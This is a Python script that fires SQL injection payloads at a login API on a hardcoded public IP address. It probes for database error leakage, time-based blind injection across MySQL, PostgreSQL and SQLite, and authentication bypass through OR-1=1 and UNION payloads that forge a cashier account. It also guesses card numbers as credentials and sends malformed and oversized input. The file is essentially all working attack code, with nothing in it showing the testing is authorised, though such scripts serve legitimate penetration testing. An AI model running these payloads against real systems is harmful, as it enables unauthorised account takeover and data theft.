#!/usr/bin/env python3
"""Test SQL injection on login endpoint with various database syntaxes."""
import requests
import time

BASE = "http://54.151.159.120:8080"

def test_sqli(username, password):
    try:
        start = time.time()
        resp = requests.post(f"{BASE}/api/v1/auth/login",
                           json={"username": username, "password": password},
                           timeout=10)
        elapsed = time.time() - start
        return resp.status_code, resp.text, elapsed
    except Exception as e:
        return 0, str(e), 0

# Test 1: Database error leakage
print("=== DATABASE ERROR LEAKAGE ===")
error_payloads = [
    ("admin'", "x"),                     # Unclosed quote
    ("admin' OR '1'='1", "x"),
    ('admin" OR "1"="1', "x"),           # Double quotes
    ("admin\\", "x"),                     # Escape attempt
    ("admin'; SELECT 1--", "x"),
    ("1' AND 1=CAST((SELECT 1) AS INT)--", "x"),
    ("admin' AND 1=CONVERT(INT,(SELECT @@version))--", "x"),  # MSSQL
]
for u, p in error_payloads:
    sc, body, elapsed = test_sqli(u, p)
    if "invalid credentials" not in body.lower() and "invalid request" not in body.lower() and "username required" not in body.lower():
        print(f"  {u!r}: {sc} | {body[:200]}")

# Test 2: Time-based with different DB functions
print("\n=== TIME-BASED (different DBs) ===")
time_payloads = [
    # MySQL
    ("admin' AND SLEEP(3)-- ", "x"),
    ("admin' AND SLEEP(3)#", "x"),
    ("1' AND SLEEP(3) AND '1'='1", "x"),
    # PostgreSQL  
    ("admin' AND pg_sleep(3)--", "x"),
    ("1' AND 1=(SELECT 1 FROM pg_sleep(3))--", "x"),
    # SQLite
    ("admin' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(300000000/2))))--", "x"),
    # Generic heavy
    ("admin' AND 1=(SELECT COUNT(*) FROM generate_series(1,50000000))--", "x"),
]
for u, p in time_payloads:
    sc, body, elapsed = test_sqli(u, p)
    if elapsed > 2.0:
        print(f"  DELAY {elapsed:.2f}s: {u!r}")
        break
else:
    print("  No time-based delays detected")

# Test 3: Numeric username bypass
print("\n=== NUMERIC/BOOLEAN BYPASS ===")
bool_payloads = [
    ("1", "1"),
    ("true", "true"),
    ("admin'--", "x"),
    ("admin'#", "x"),
    ("' OR '1'='1'--", "x"),
    ("' OR 1=1--", "x"),
    ("' OR 1=1#", "x"),
    ("') OR ('1'='1", "x"),
    ("admin' OR '1'='1' LIMIT 1--", "x"),
    ("' UNION SELECT 1,'a','$2a$10$...','CASHIER','','',''--", "x"),
]
for u, p in bool_payloads:
    sc, body, _ = test_sqli(u, p)
    if "invalid credentials" not in body.lower() and "invalid request" not in body.lower() and "username required" not in body.lower():
        print(f"  {u!r}: {sc} | {body[:200]}")

# Test 4: Try with card_number field
print("\n=== CARD NUMBER LOGIN ===")
for card in ["1", "1000", "1001", "10000", "0", "0000000001", "CARD-001", "OC-0001"]:
    sc, body, _ = test_sqli(card, card)  # card as both username and password
    if "invalid credentials" not in body.lower():
        print(f"  {card}: {sc} | {body[:200]}")

# Test 5: What does the "invalid request" error tell us?
print("\n=== INVALID REQUEST PROBE ===")
resp = requests.post(f"{BASE}/api/v1/auth/login",
                     data='not json',
                     headers={"Content-Type": "text/plain"},
                     timeout=10)
print(f"  text/plain: {resp.status_code} | {resp.text[:200]}")

resp = requests.post(f"{BASE}/api/v1/auth/login",
                     json={"username": "a"*10000, "password": "x"},
                     timeout=10)
print(f"  long username: {resp.status_code} | {resp.text[:200]}")

print("\n=== DONE ===")
